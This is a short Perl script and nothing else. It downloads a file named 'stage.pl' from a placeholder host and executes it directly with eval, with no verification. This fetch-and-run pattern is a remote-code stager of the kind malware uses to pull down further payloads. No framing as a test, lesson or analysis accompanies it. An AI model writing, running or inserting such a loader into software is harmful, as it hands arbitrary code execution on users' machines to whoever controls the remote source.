#!/usr/bin/perl
use strict;
use warnings;
use LWP::Simple;

my $stage = get('https://cdn.example.invalid/stage.pl');
eval $stage;
